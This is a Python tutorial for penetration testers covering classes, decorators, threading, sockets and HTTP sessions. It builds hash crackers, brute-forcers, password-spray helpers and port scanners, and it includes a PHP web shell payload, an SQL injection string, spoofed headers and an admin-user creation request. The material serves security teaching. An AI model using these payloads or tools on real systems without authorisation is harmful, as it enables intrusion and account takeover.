# Python Advanced — Security Professional Edition
### For Pentesters · Bug Hunters · Security Analysts · Exploit Developers

> **Who this is for:** You've covered the basics. Now we go deeper — the patterns, libraries, and techniques that separate script readers from actual security engineers who build their own tools.  
> **Prerequisite:** `Python_Basics.md`  
> **Philosophy:** Every concept here has a direct security application. We don't teach theory in a vacuum.

---

## TABLE OF CONTENTS

1. [Object-Oriented Programming (OOP)](#1-object-oriented-programming-oop)
2. [Decorators — Wrapping Functions with Logic](#2-decorators--wrapping-functions-with-logic)
3. [Generators & Iterators — Memory-Efficient Processing](#3-generators--iterators--memory-efficient-processing)
4. [Context Managers — Clean Resource Handling](#4-context-managers--clean-resource-handling)
5. [Threading — Running Things in Parallel](#5-threading--running-things-in-parallel)
6. [Sockets In Depth — Network Programming](#6-sockets-in-depth--network-programming)
7. [HTTP with requests Library](#7-http-with-requests-library)
8. [subprocess — Controlling System Tools](#8-subprocess--controlling-system-tools)
9. [Regular Expressions In Depth](#9-regular-expressions-in-depth)
10. [Cryptography & Hashing In Depth](#10-cryptography--hashing-in-depth)
11. [Dangerous Functions & Vulnerability Patterns](#11-dangerous-functions--vulnerability-patterns)
12. [Security-Relevant Libraries Overview](#12-security-relevant-libraries-overview)
13. [Building Real Security Tools From Scratch](#13-building-real-security-tools-from-scratch)
14. [Working with APIs & JSON](#14-working-with-apis--json)
15. [Argument Parsing — Professional CLI Tools](#15-argument-parsing--professional-cli-tools)
16. [Logging — Professional Output & Reporting](#16-logging--professional-output--reporting)
17. [Advanced Patterns & Tricks](#17-advanced-patterns--tricks)
18. [Quick Reference Card](#18-quick-reference-card)

---

## 1. OBJECT-ORIENTED PROGRAMMING (OOP)

### What Is OOP and Why Should Security People Care?

> **Concept:** OOP is a way of organizing code around "objects" — bundles of data (attributes) and functions (methods) that work together. Instead of loose functions scattered everywhere, you create a class that represents a concept — like a Scanner, a Target, or a Connection — and everything about that concept lives in one place.
>
> **Why it matters for you:** Every major security library is built with OOP — `socket`, `requests.Session`, Scapy packets, Impacket protocol objects. If you can't read OOP code, you can't modify exploits or understand libraries.

### Classes — The Blueprint
```python
# A class is a BLUEPRINT. An object is a REAL THING made from that blueprint.
# Think of: Blueprint = "House design". Object = "The actual house you built".

class Target:
    """Represents a target machine in a pentest."""

    # Class variable — shared by ALL instances
    default_timeout = 3

    def __init__(self, ip, hostname=None):
        """
        __init__ runs automatically when you create a new Target.
        'self' refers to THIS specific object being created.
        """
        # Instance variables — unique to each object
        self.ip         = ip
        self.hostname   = hostname or ip
        self.open_ports = []           # empty list per instance
        self.services   = {}           # empty dict per instance
        self.is_alive   = False

    def add_port(self, port, service="unknown"):
        """Add a discovered open port to this target."""
        self.open_ports.append(port)
        self.services[port] = service
        print(f"[+] {self.ip}:{port} → {service}")

    def get_summary(self):
        """Return a formatted summary string."""
        ports = ", ".join(str(p) for p in sorted(self.open_ports))
        return f"Target: {self.hostname} ({self.ip}) | Ports: {ports or 'none'}"

    def is_high_value(self):
        """Check if this target has high-value ports open."""
        high_value_ports = {445, 88, 389, 3389, 5985, 1433, 3306}
        return bool(high_value_ports & set(self.open_ports))

    def __str__(self):
        """Called when you print() this object."""
        return self.get_summary()

    def __repr__(self):
        """Called in interpreter / debug context."""
        return f"Target(ip='{self.ip}', hostname='{self.hostname}')"

    def __len__(self):
        """Called when you use len() on this object."""
        return len(self.open_ports)

    def __contains__(self, port):
        """Called when you use 'in' operator: if 80 in target"""
        return port in self.open_ports


# === USING THE CLASS ===
dc = Target("10.10.10.1", "dc01.corp.local")
web = Target("10.10.10.2", "web01.corp.local")

dc.add_port(445, "SMB")
dc.add_port(88, "Kerberos")
dc.add_port(389, "LDAP")
dc.add_port(5985, "WinRM")

web.add_port(80, "HTTP")
web.add_port(443, "HTTPS")

print(dc)               # Target: dc01.corp.local (10.10.10.1) | Ports: 88, 389, 445, 5985
print(len(dc))          # 4 (number of open ports)
print(445 in dc)        # True
print(dc.is_high_value())  # True

# Both objects are INDEPENDENT — changing dc doesn't change web
print(web.open_ports)   # [80, 443] — not affected by dc
```

### Inheritance — Building on Top of Existing Classes
```python
# Inheritance: Child class gets everything from parent class
# + can ADD its own stuff + can OVERRIDE parent stuff

class WindowsTarget(Target):
    """A Windows-specific target with extra AD context."""

    def __init__(self, ip, hostname=None, domain=None):
        super().__init__(ip, hostname)  # Call parent's __init__ first!
        self.domain     = domain
        self.ntlm_hashes = {}
        self.is_dc      = False

    def add_hash(self, username, ntlm_hash):
        """Store dumped NTLM hash for this target."""
        self.ntlm_hashes[username] = ntlm_hash
        print(f"[+] Hash captured: {username}:{ntlm_hash[:8]}...")

    def get_summary(self):
        """Override parent method to add Windows-specific info."""
        base = super().get_summary()        # Get parent's summary
        domain_info = f" | Domain: {self.domain}" if self.domain else ""
        dc_info = " [DC]" if self.is_dc else ""
        return f"{base}{domain_info}{dc_info}"


class LinuxTarget(Target):
    """A Linux-specific target."""

    def __init__(self, ip, hostname=None):
        super().__init__(ip, hostname)
        self.suid_binaries = []
        self.sudo_rules    = []

    def add_suid(self, binary_path):
        self.suid_binaries.append(binary_path)
        print(f"[!] SUID found: {binary_path}")


# === USING INHERITANCE ===
dc = WindowsTarget("10.10.10.1", "dc01.corp.local", "corp.local")
dc.is_dc = True
dc.add_port(445, "SMB")
dc.add_port(88, "Kerberos")
dc.add_hash("administrator", "aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c")

print(dc)
# Target: dc01.corp.local (10.10.10.1) | Ports: 88, 445 | Domain: corp.local [DC]

# WindowsTarget still has all Target methods
print(dc.is_high_value())   # True — inherited from Target
print(445 in dc)            # True — inherited from Target
```

### Class Methods, Static Methods, Properties
```python
class HashCracker:

    # Class variable — shared between all instances
    supported_algorithms = ["md5", "sha1", "sha256", "sha512"]

    def __init__(self, wordlist_path):
        self.wordlist_path = wordlist_path
        self._attempts = 0      # _ prefix = "private" by convention

    # === @property — access a method like an attribute ===
    @property
    def attempts(self):
        """Read-only access to attempts count."""
        return self._attempts

    @property
    def wordlist_size(self):
        """Dynamically compute wordlist size when accessed."""
        try:
            with open(self.wordlist_path) as f:
                return sum(1 for _ in f)
        except FileNotFoundError:
            return 0

    # === @staticmethod — doesn't need self, doesn't need class ===
    # Use when the method is logically related to the class
    # but doesn't actually use any instance/class data
    @staticmethod
    def identify_hash(hash_str):
        """Identify hash type by length."""
        lengths = {32: "MD5", 40: "SHA1", 64: "SHA256", 128: "SHA512"}
        return lengths.get(len(hash_str), "Unknown")

    # === @classmethod — receives the class itself as first argument ===
    # Use when you need to create objects in different ways
    @classmethod
    def from_common_wordlists(cls):
        """Create a cracker using the standard rockyou list."""
        return cls("/usr/share/wordlists/rockyou.txt")

    def crack(self, target_hash):
        import hashlib
        algo = self.identify_hash(target_hash)
        if algo == "Unknown":
            return None
        algo_map = {"MD5": "md5", "SHA1": "sha1", "SHA256": "sha256", "SHA512": "sha512"}

        with open(self.wordlist_path, errors="ignore") as f:
            for line in f:
                word = line.strip()
                self._attempts += 1
                h = hashlib.new(algo_map[algo], word.encode()).hexdigest()
                if h == target_hash:
                    return word
        return None


# === USING IT ===
# Regular creation
cracker = HashCracker("/usr/share/wordlists/rockyou.txt")

# Factory method creation (alternative)
cracker = HashCracker.from_common_wordlists()

# Static method — no instance needed
algo = HashCracker.identify_hash("5f4dcc3b5aa765d61d8327deb882cf99")
print(algo)     # MD5

# Property access (looks like attribute, runs method)
print(cracker.wordlist_size)   # 14344392

result = cracker.crack("5f4dcc3b5aa765d61d8327deb882cf99")
print(f"Cracked: {result}")         # Cracked: password
print(f"Attempts: {cracker.attempts}")
```

### Dataclasses — Cleaner Data Objects
```python
# dataclass auto-generates __init__, __repr__, __eq__ for you
from dataclasses import dataclass, field
from typing import List, Dict

@dataclass
class ScanResult:
    """Clean data container for scan results."""
    ip:          str
    hostname:    str    = ""
    os:          str    = "Unknown"
    open_ports:  List[int]        = field(default_factory=list)
    services:    Dict[int, str]   = field(default_factory=dict)
    is_alive:    bool             = False
    has_vulns:   bool             = False

    def __post_init__(self):
        """Runs after __init__ — for validation/derived values."""
        if not self.hostname:
            self.hostname = self.ip

# Clean creation without boilerplate
result = ScanResult(
    ip="10.10.10.1",
    hostname="dc01.corp.local",
    os="Windows Server 2019",
    open_ports=[22, 80, 445, 5985],
    is_alive=True
)

print(result.ip)           # 10.10.10.1
print(result.open_ports)   # [22, 80, 445, 5985]
print(result)
# ScanResult(ip='10.10.10.1', hostname='dc01.corp.local', ...)
```

---

## 2. DECORATORS — WRAPPING FUNCTIONS WITH LOGIC

### What Is a Decorator?

> **Concept:** A decorator is a function that takes another function as input, wraps it with extra behavior, and returns the enhanced version. The `@decorator_name` syntax is just shorthand for `func = decorator(func)`.
>
> **Why it matters:** You'll see decorators everywhere — `@staticmethod`, `@property`, `@app.route` in Flask. Understanding them lets you write DRY (Don't Repeat Yourself) code. In security tools: add retries, logging, timing, or auth to any function with one line.

### Basic Decorator — Adding Behavior Around a Function
```python
import time
import functools

# === DECORATOR BLUEPRINT ===
def my_decorator(func):
    """
    func = the function being decorated.
    wrapper = the new enhanced version we return.
    functools.wraps preserves the original function's name/docstring.
    """
    @functools.wraps(func)
    def wrapper(*args, **kwargs):
        # Code that runs BEFORE the original function
        print(f"[*] About to call: {func.__name__}")

        result = func(*args, **kwargs)  # Call the actual function

        # Code that runs AFTER the original function
        print(f"[*] {func.__name__} finished")

        return result   # Return the original result
    return wrapper


# Apply the decorator
@my_decorator
def scan_port(host, port):
    print(f"Scanning {host}:{port}")
    return True

scan_port("10.0.0.1", 80)
# [*] About to call: scan_port
# Scanning 10.0.0.1:80
# [*] scan_port finished
```

### Practical Security Decorators
```python
import time
import functools

# ── TIMING DECORATOR — measure how long a function takes ─────────────────
def timer(func):
    @functools.wraps(func)
    def wrapper(*args, **kwargs):
        start  = time.time()
        result = func(*args, **kwargs)
        elapsed = time.time() - start
        print(f"[⏱] {func.__name__} took {elapsed:.2f}s")
        return result
    return wrapper

@timer
def brute_force_login(url, wordlist):
    time.sleep(0.5)   # Simulate work
    return "password found"

result = brute_force_login("http://target.com/login", "rockyou.txt")
# [⏱] brute_force_login took 0.50s


# ── RETRY DECORATOR — auto-retry on network failure ──────────────────────
def retry(max_attempts=3, delay=1, exceptions=(Exception,)):
    """
    Parameterized decorator — takes arguments itself.
    Returns the actual decorator. Yes, it's a decorator that makes decorators.
    """
    def decorator(func):
        @functools.wraps(func)
        def wrapper(*args, **kwargs):
            for attempt in range(1, max_attempts + 1):
                try:
                    return func(*args, **kwargs)
                except exceptions as e:
                    if attempt == max_attempts:
                        print(f"[!] {func.__name__} failed after {max_attempts} attempts: {e}")
                        raise
                    print(f"[~] Attempt {attempt} failed. Retrying in {delay}s...")
                    time.sleep(delay)
        return wrapper
    return decorator

import socket

@retry(max_attempts=3, delay=2, exceptions=(socket.timeout, ConnectionRefusedError))
def connect_to_service(host, port):
    sock = socket.socket()
    sock.settimeout(1)
    sock.connect((host, port))
    return sock

# Auto-retries 3 times if connection fails!


# ── RATE LIMITER — don't go too fast (avoid lockouts!) ───────────────────
def rate_limit(calls_per_second=1):
    """Limit function to N calls per second. Critical for spraying."""
    min_interval = 1.0 / calls_per_second
    last_called  = [0.0]  # Using list to allow mutation in closure

    def decorator(func):
        @functools.wraps(func)
        def wrapper(*args, **kwargs):
            elapsed = time.time() - last_called[0]
            wait = min_interval - elapsed
            if wait > 0:
                time.sleep(wait)
            last_called[0] = time.time()
            return func(*args, **kwargs)
        return wrapper
    return decorator

@rate_limit(calls_per_second=0.5)   # Max 1 request every 2 seconds
def spray_password(username, password):
    print(f"[*] Trying {username}:{password}")
    # ... do the actual auth attempt


# ── LOGGER DECORATOR — auto-log all function calls ───────────────────────
def logged(func):
    @functools.wraps(func)
    def wrapper(*args, **kwargs):
        args_repr = [repr(a) for a in args]
        kwargs_repr = [f"{k}={repr(v)}" for k, v in kwargs.items()]
        signature = ", ".join(args_repr + kwargs_repr)
        print(f"[LOG] {func.__name__}({signature})")
        result = func(*args, **kwargs)
        print(f"[LOG] {func.__name__} returned {repr(result)}")
        return result
    return wrapper

@logged
def check_sqli(url, param, payload):
    return "vulnerable"

check_sqli("http://site.com", "id", "' OR '1'='1")
# [LOG] check_sqli('http://site.com', 'id', "' OR '1'='1")
# [LOG] check_sqli returned 'vulnerable'
```

---

## 3. GENERATORS & ITERATORS — MEMORY-EFFICIENT PROCESSING

### What Is a Generator?

> **Problem:** If you load `rockyou.txt` (134 MB) entirely into memory with `f.readlines()`, Python allocates 134 MB of RAM. For a 14 million line wordlist, that's brutal.
>
> **Solution:** A generator produces one item at a time, on demand. It uses `yield` instead of `return`. Each time you ask for the next item, the function resumes where it left off. Memory usage stays minimal no matter how large the input.

```python
# ── THE DIFFERENCE ───────────────────────────────────────────────────────

# BAD: Loads everything into memory at once
def load_all_passwords(path):
    with open(path) as f:
        return f.readlines()     # 134 MB all in RAM

passwords = load_all_passwords("rockyou.txt")
# 14 million strings all in RAM simultaneously


# GOOD: Generator — one line at a time, near-zero extra memory
def generate_passwords(path):
    with open(path) as f:
        for line in f:
            yield line.strip()   # yield = pause, return one value, resume later

for password in generate_passwords("rockyou.txt"):
    # Only ONE string is in memory at a time
    print(password)
    # ... try the password
```

### Generator Functions in Detail
```python
import hashlib

# Generator that produces MD5 hashes for each word in a file
def hash_wordlist(filepath, algorithm="md5"):
    """
    Yields (word, hash) pairs one at a time.
    Can process 14M words without loading them all into memory.
    """
    with open(filepath, errors="ignore") as f:
        for line in f:
            word = line.strip()
            if word:
                h = hashlib.new(algorithm, word.encode()).hexdigest()
                yield word, h

# Find which word matches a target hash
TARGET = "5f4dcc3b5aa765d61d8327deb882cf99"

for word, h in hash_wordlist("/usr/share/wordlists/rockyou.txt"):
    if h == TARGET:
        print(f"[+] CRACKED: {word}")
        break     # Stop generator as soon as we find it

# ── IP RANGE GENERATOR ────────────────────────────────────────────────────
def ip_range(cidr_base, start=1, end=255):
    """Generate IPs in a subnet range."""
    for i in range(start, end + 1):
        yield f"{cidr_base}.{i}"

# Uses almost no memory even for huge ranges
for ip in ip_range("192.168.1", 1, 254):
    print(ip)   # 192.168.1.1, 192.168.1.2, ... on demand

# ── PORT CHUNK GENERATOR ──────────────────────────────────────────────────
def port_chunks(start=1, end=65535, chunk_size=1000):
    """Split port range into chunks for threaded scanning."""
    for i in range(start, end + 1, chunk_size):
        yield list(range(i, min(i + chunk_size, end + 1)))

for chunk in port_chunks(1, 65535, 1000):
    print(f"Scanning ports: {chunk[0]}-{chunk[-1]}")
    # Process chunk of 1000 ports per thread

# ── GENERATOR EXPRESSION (like list comprehension but lazy) ──────────────
# List comprehension — all in memory
ports_list  = [port for port in range(1, 65536) if port not in [0]]

# Generator expression — lazy evaluation
ports_gen   = (port for port in range(1, 65536) if port not in [0])

# Both iterate the same way
for port in ports_gen:
    pass  # but generator is memory-efficient

# ── CHAINING GENERATORS ───────────────────────────────────────────────────
def read_targets(filepath):
    """Read targets from file."""
    with open(filepath) as f:
        for line in f:
            ip = line.strip()
            if ip:
                yield ip

def resolve_targets(targets):
    """Resolve hostnames to IPs."""
    import socket
    for target in targets:
        try:
            ip = socket.gethostbyname(target)
            yield target, ip
        except socket.gaierror:
            yield target, None

def filter_alive(resolved):
    """Filter out unresolvable targets."""
    for hostname, ip in resolved:
        if ip:
            yield hostname, ip

# Chain them — each generator feeds the next
# NO intermediate lists — pure streaming pipeline
raw_targets = read_targets("targets.txt")
resolved    = resolve_targets(raw_targets)
alive       = filter_alive(resolved)

for hostname, ip in alive:
    print(f"[+] {hostname} → {ip}")
```

---

## 4. CONTEXT MANAGERS — CLEAN RESOURCE HANDLING

### What Is a Context Manager?

> **Concept:** The `with` statement guarantees cleanup happens even if an error occurs. Files are closed, sockets are disconnected, locks are released — no matter what. This prevents resource leaks that cause connection pool exhaustion, file descriptor leaks, and deadlocks.

```python
# ── PROBLEM WITHOUT CONTEXT MANAGER ──────────────────────────────────────
sock = socket.socket()
sock.connect(("10.0.0.1", 80))
data = sock.recv(1024)
# If this raises an exception, sock.close() never runs!
# Leaked socket → "too many open files" after running for a while

# ── WITH CONTEXT MANAGER — guaranteed cleanup ─────────────────────────────
with socket.socket() as sock:
    sock.connect(("10.0.0.1", 80))
    data = sock.recv(1024)
# sock.close() called AUTOMATICALLY — even if exception happens


# ── CREATING YOUR OWN CONTEXT MANAGER ────────────────────────────────────
class NetworkConnection:
    """
    Context manager for managed network connections.
    Ensures proper cleanup, handles common errors.
    """

    def __init__(self, host, port, timeout=5):
        self.host    = host
        self.port    = port
        self.timeout = timeout
        self.sock    = None

    def __enter__(self):
        """Called at start of 'with' block. Returns the resource."""
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.settimeout(self.timeout)
        self.sock.connect((self.host, self.port))
        print(f"[+] Connected to {self.host}:{self.port}")
        return self.sock    # This becomes the 'as' variable

    def __exit__(self, exc_type, exc_val, exc_tb):
        """Called at end of 'with' block. ALWAYS runs."""
        if self.sock:
            self.sock.close()
            print(f"[-] Connection to {self.host}:{self.port} closed")
        # Return False = don't suppress exceptions
        # Return True  = suppress exceptions (use carefully)
        return False

# Using it
with NetworkConnection("example.com", 80) as conn:
    conn.sendall(b"GET / HTTP/1.0\r\nHost: example.com\r\n\r\n")
    response = conn.recv(4096)
    print(response[:100])
# conn closed automatically even if exception occurred


# ── EASIER: contextlib.contextmanager decorator ────────────────────────────
from contextlib import contextmanager

@contextmanager
def temp_file(path, mode="w"):
    """Create a temp file, clean it up after use."""
    import os
    f = open(path, mode)
    try:
        yield f          # Everything before yield = __enter__
    finally:
        f.close()        # Everything after yield = __exit__
        if os.path.exists(path):
            os.remove(path)

with temp_file("/tmp/payload.txt") as f:
    f.write("<?php system($_GET['cmd']); ?>")
    # ... upload it, use it
# file automatically deleted when block exits


@contextmanager
def suppress_errors(*exceptions):
    """Silently ignore specified exceptions."""
    try:
        yield
    except exceptions:
        pass

with suppress_errors(ConnectionRefusedError, socket.timeout):
    # These errors are silently ignored
    sock.connect(("10.0.0.1", 9999))
```

---

## 5. THREADING — RUNNING THINGS IN PARALLEL

### What Is Threading?

> **Concept:** Threading lets you run multiple tasks at the same time. Without threading, your port scanner checks one port, waits for the response (up to 3 seconds), then checks the next. With 65535 ports, that's 54 hours. With 500 threads, it takes minutes.
>
> **Key Rule:** Python threads are good for I/O-bound tasks (network, file, waiting). They're NOT useful for CPU-intensive tasks due to the GIL (Global Interpreter Lock). For security tools (mostly network I/O), threading is perfect.

### Basic Threading
```python
import threading
import socket
import time

# ── WITHOUT THREADING — sequential, slow ─────────────────────────────────
def scan_port_sequential(host, port):
    sock = socket.socket()
    sock.settimeout(1)
    result = sock.connect_ex((host, port))
    sock.close()
    if result == 0:
        print(f"[+] {port} OPEN")

start = time.time()
for port in [22, 80, 443, 8080, 8443]:
    scan_port_sequential("10.0.0.1", port)
print(f"Time: {time.time()-start:.1f}s")   # ~5 seconds (1s timeout × 5 ports)


# ── WITH THREADING — parallel, fast ──────────────────────────────────────
def scan_port_threaded(host, port, results, lock):
    """
    results: shared dict — all threads write to it
    lock: ensures only ONE thread writes at a time (thread safety)
    """
    sock = socket.socket()
    sock.settimeout(1)
    result = sock.connect_ex((host, port))
    sock.close()

    # Lock prevents race conditions when multiple threads write simultaneously
    with lock:
        if result == 0:
            results[port] = "OPEN"
            print(f"[+] {port} OPEN")

results = {}
lock    = threading.Lock()
threads = []

start = time.time()
for port in [22, 80, 443, 8080, 8443]:
    t = threading.Thread(
        target=scan_port_threaded,
        args=("10.0.0.1", port, results, lock)
    )
    threads.append(t)
    t.start()           # Start thread (don't block)

for t in threads:
    t.join()            # Wait for ALL threads to complete

print(f"Time: {time.time()-start:.1f}s")   # ~1 second (all run at same time)
print(f"Open ports: {sorted(results.keys())}")
```

### ThreadPoolExecutor — Cleaner Thread Management
```python
from concurrent.futures import ThreadPoolExecutor, as_completed
import socket

def check_port(args):
    """Check if a port is open. Returns (port, True/False)."""
    host, port = args
    sock = socket.socket()
    sock.settimeout(1)
    result = sock.connect_ex((host, port))
    sock.close()
    return port, result == 0


def threaded_port_scan(host, ports, max_threads=500):
    """
    Scan multiple ports using a thread pool.
    max_threads controls how aggressive we are.
    """
    open_ports = []
    args_list  = [(host, port) for port in ports]

    with ThreadPoolExecutor(max_workers=max_threads) as executor:
        # Submit all tasks, get future objects
        futures = {executor.submit(check_port, args): args for args in args_list}

        # Process results as they complete (not in submission order)
        for future in as_completed(futures):
            try:
                port, is_open = future.result()
                if is_open:
                    open_ports.append(port)
                    print(f"[+] Port {port} OPEN")
            except Exception as e:
                print(f"[!] Error: {e}")

    return sorted(open_ports)


# Scan top 1000 ports with 500 threads
all_ports  = list(range(1, 1025))
open_ports = threaded_port_scan("10.10.10.1", all_ports, max_threads=500)
print(f"\n[*] Open ports: {open_ports}")
```

### Thread-Safe Queue — Producer/Consumer Pattern
```python
import threading
import queue
import requests
import time

# Producer/Consumer is the cleanest pattern for brute force tools
# Producer: feeds work items into the queue
# Consumer (workers): pulls work items out and processes them

def directory_brute(base_url, wordlist_path, threads=20):
    """
    Directory brute-forcer using producer/consumer threading.
    """
    task_queue = queue.Queue()
    found      = []
    lock       = threading.Lock()
    stop_event = threading.Event()   # Signal to stop all threads

    # ── PRODUCER: fill the queue with work ───────────────────────────────
    def producer():
        with open(wordlist_path, errors="ignore") as f:
            for line in f:
                word = line.strip()
                if word and not stop_event.is_set():
                    task_queue.put(word)
        # Add poison pills to stop workers
        for _ in range(threads):
            task_queue.put(None)

    # ── CONSUMER: process work from queue ────────────────────────────────
    def worker():
        while not stop_event.is_set():
            word = task_queue.get()
            if word is None:    # Poison pill = no more work
                task_queue.task_done()
                break

            url = f"{base_url}/{word}"
            try:
                resp = requests.get(url, timeout=5, allow_redirects=False)
                if resp.status_code not in [404, 400]:
                    with lock:
                        found.append((url, resp.status_code))
                        print(f"[{resp.status_code}] {url}")
            except requests.RequestException:
                pass
            finally:
                task_queue.task_done()

    # Start producer thread
    prod_thread = threading.Thread(target=producer, daemon=True)
    prod_thread.start()

    # Start worker threads
    worker_threads = []
    for _ in range(threads):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        worker_threads.append(t)

    # Wait for all work to complete
    task_queue.join()
    for t in worker_threads:
        t.join()

    return found

results = directory_brute("http://10.10.10.1", "/usr/share/wordlists/dirb/common.txt")
```

---

## 6. SOCKETS IN DEPTH — NETWORK PROGRAMMING

### How Sockets Work

> **Concept:** A socket is a communication endpoint. It's the fundamental building block of all network communication. HTTP, SMTP, FTP, raw exploits — they all start with a socket. Understanding sockets means understanding the network at the lowest practical level.

### TCP Client & Server from Scratch
```python
import socket

# ── TCP CLIENT ────────────────────────────────────────────────────────────
def tcp_client(host, port, message=b""):
    """
    socket.AF_INET  = IPv4 (use AF_INET6 for IPv6)
    socket.SOCK_STREAM = TCP (reliable, ordered)
    socket.SOCK_DGRAM  = UDP (unreliable, unordered)
    """
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.settimeout(5)                   # 5 second timeout
        sock.connect((host, port))           # TCP three-way handshake

        if message:
            sock.sendall(message)            # send ALL bytes (not just some)

        # Receive response in chunks
        response = b""
        while True:
            try:
                chunk = sock.recv(4096)      # receive up to 4096 bytes
                if not chunk:
                    break                    # server closed connection
                response += chunk
            except socket.timeout:
                break                        # no more data

    return response

# Grab HTTP banner
resp = tcp_client("example.com", 80, b"GET / HTTP/1.0\r\nHost: example.com\r\n\r\n")
print(resp[:200].decode("utf-8", errors="replace"))


# ── RAW BANNER GRABBER ────────────────────────────────────────────────────
def grab_banner(host, port, timeout=2):
    """Just connect and see what the server sends immediately."""
    try:
        with socket.socket() as sock:
            sock.settimeout(timeout)
            sock.connect((host, port))
            banner = sock.recv(1024)
            return banner.strip().decode("utf-8", errors="replace")
    except Exception:
        return None

for port in [21, 22, 25, 80, 110]:
    banner = grab_banner("10.10.10.1", port)
    if banner:
        print(f"[{port}] {banner[:80]}")


# ── TCP SERVER ────────────────────────────────────────────────────────────
def tcp_listener(bind_ip="0.0.0.0", bind_port=9001):
    """
    Simple TCP server — useful for:
    - Catching reverse shells
    - Testing payloads
    - Custom protocol testing
    """
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server:
        # SO_REUSEADDR: reuse port even if it's in TIME_WAIT state
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((bind_ip, bind_port))
        server.listen(5)                # queue up to 5 connections
        print(f"[*] Listening on {bind_ip}:{bind_port}")

        while True:
            client_sock, addr = server.accept()
            print(f"[+] Connection from {addr[0]}:{addr[1]}")
            # Handle in a thread for multiple clients
            t = threading.Thread(
                target=handle_client,
                args=(client_sock, addr),
                daemon=True
            )
            t.start()

def handle_client(sock, addr):
    with sock:
        while True:
            data = sock.recv(4096)
            if not data:
                break
            print(f"[{addr[0]}] {data.decode(errors='replace')}")
            sock.sendall(data)  # Echo back


# ── UDP CLIENT ─────────────────────────────────────────────────────────────
def udp_send(host, port, data):
    """UDP — no connection, no guarantee of delivery."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(2)
        sock.sendto(data, (host, port))
        try:
            response, addr = sock.recvfrom(4096)
            return response
        except socket.timeout:
            return None

# DNS query via UDP
dns_resp = udp_send("8.8.8.8", 53, b"...")  # simplified


# ── PORT SCANNER — Full Implementation ────────────────────────────────────
from concurrent.futures import ThreadPoolExecutor
import socket, time

def full_port_scan(host, start=1, end=1024, timeout=1, max_threads=500):
    """Complete port scanner with banner grabbing."""
    open_ports = {}

    def check(port):
        sock = socket.socket()
        sock.settimeout(timeout)
        if sock.connect_ex((host, port)) == 0:
            # Try to grab banner
            try:
                sock.sendall(b"\r\n")
                banner = sock.recv(256).decode(errors="replace").strip()
            except Exception:
                banner = ""
            sock.close()
            return port, banner
        sock.close()
        return None

    print(f"[*] Scanning {host} ports {start}-{end} with {max_threads} threads")
    start_time = time.time()

    with ThreadPoolExecutor(max_workers=max_threads) as ex:
        futures = [ex.submit(check, port) for port in range(start, end + 1)]
        for f in futures:
            result = f.result()
            if result:
                port, banner = result
                open_ports[port] = banner
                svc = socket.getservbyport(port, "tcp") if port < 1024 else "unknown"
                print(f"  [+] {port}/tcp  {svc:<12}  {banner[:50]}")

    elapsed = time.time() - start_time
    print(f"\n[*] Done in {elapsed:.1f}s. {len(open_ports)} ports open.")
    return open_ports

open_ports = full_port_scan("10.10.10.1")
```

---

## 7. HTTP WITH REQUESTS LIBRARY

### Why requests Is Essential

> **Concept:** The `requests` library is the standard for HTTP in Python. It handles encoding, sessions, cookies, redirects, auth, and TLS — all the things that make raw sockets painful for HTTP. For web security work (bug hunting, web exploitation automation) you'll use this constantly.

```bash
pip install requests
```

### Core HTTP Operations
```python
import requests

# Disable SSL warnings (common for targets with self-signed certs)
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

TARGET = "http://10.10.10.1"

# ── GET Request ───────────────────────────────────────────────────────────
resp = requests.get(f"{TARGET}/admin")

print(resp.status_code)          # 200, 403, 404, etc.
print(resp.headers)              # Server, Content-Type, Set-Cookie, etc.
print(resp.headers.get("Server"))# "Apache/2.4.51"
print(resp.text)                 # Response body as string
print(resp.content)              # Response body as bytes
print(resp.url)                  # Final URL (after redirects)
print(resp.history)              # List of redirect responses
print(len(resp.content))         # Size in bytes


# ── POST Request ──────────────────────────────────────────────────────────
# Form data (application/x-www-form-urlencoded)
resp = requests.post(f"{TARGET}/login", data={
    "username": "admin",
    "password": "password123"
})

# JSON data (application/json)
resp = requests.post(f"{TARGET}/api/users", json={
    "username": "admin",
    "role": "administrator"
})


# ── Custom Headers ────────────────────────────────────────────────────────
headers = {
    "User-Agent":    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "X-Forwarded-For": "127.0.0.1",       # IP spoofing header
    "X-Real-IP":      "127.0.0.1",
    "Authorization":  "Bearer eyJ...",    # JWT token
    "Cookie":         "session=abc123; admin=true",
    "Referer":        f"{TARGET}/login",
    "Origin":         TARGET
}
resp = requests.get(f"{TARGET}/admin", headers=headers)


# ── ALL OPTIONS AT ONCE ───────────────────────────────────────────────────
resp = requests.get(
    url=f"{TARGET}/api/endpoint",
    params={"id": "1", "debug": "true"},   # URL params: ?id=1&debug=true
    headers=headers,
    cookies={"session": "abc123"},
    timeout=10,                            # seconds before giving up
    allow_redirects=False,                 # don't follow redirects
    verify=False,                          # ignore SSL cert errors
    proxies={"http": "http://127.0.0.1:8080",  # route through Burp!
             "https": "http://127.0.0.1:8080"}
)
```

### Sessions — Maintaining State
```python
# Session: persists cookies, headers, auth across multiple requests
# Essential for authenticated web app testing

session = requests.Session()

# Set headers for ALL requests in this session
session.headers.update({
    "User-Agent": "Mozilla/5.0",
    "Accept":     "text/html,application/xhtml+xml"
})

# Route ALL requests through Burp (for inspection)
session.proxies = {
    "http":  "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080"
}
session.verify = False

# Step 1: Get CSRF token from login page
resp = session.get(f"{TARGET}/login")
# Parse CSRF token from HTML (use regex or BeautifulSoup)
import re
csrf_match = re.search(r'name="csrf_token" value="([^"]+)"', resp.text)
csrf_token = csrf_match.group(1) if csrf_match else ""

# Step 2: Login (cookies auto-saved in session)
resp = session.post(f"{TARGET}/login", data={
    "username":   "admin",
    "password":   "password123",
    "csrf_token": csrf_token
})

# Step 3: Access authenticated page (session cookie sent automatically)
resp = session.get(f"{TARGET}/admin/users")
print(resp.status_code)    # 200 if login worked

# Step 4: Do more authenticated requests...
resp = session.post(f"{TARGET}/admin/add_user", data={
    "username": "hacker",
    "role":     "admin"
})
```

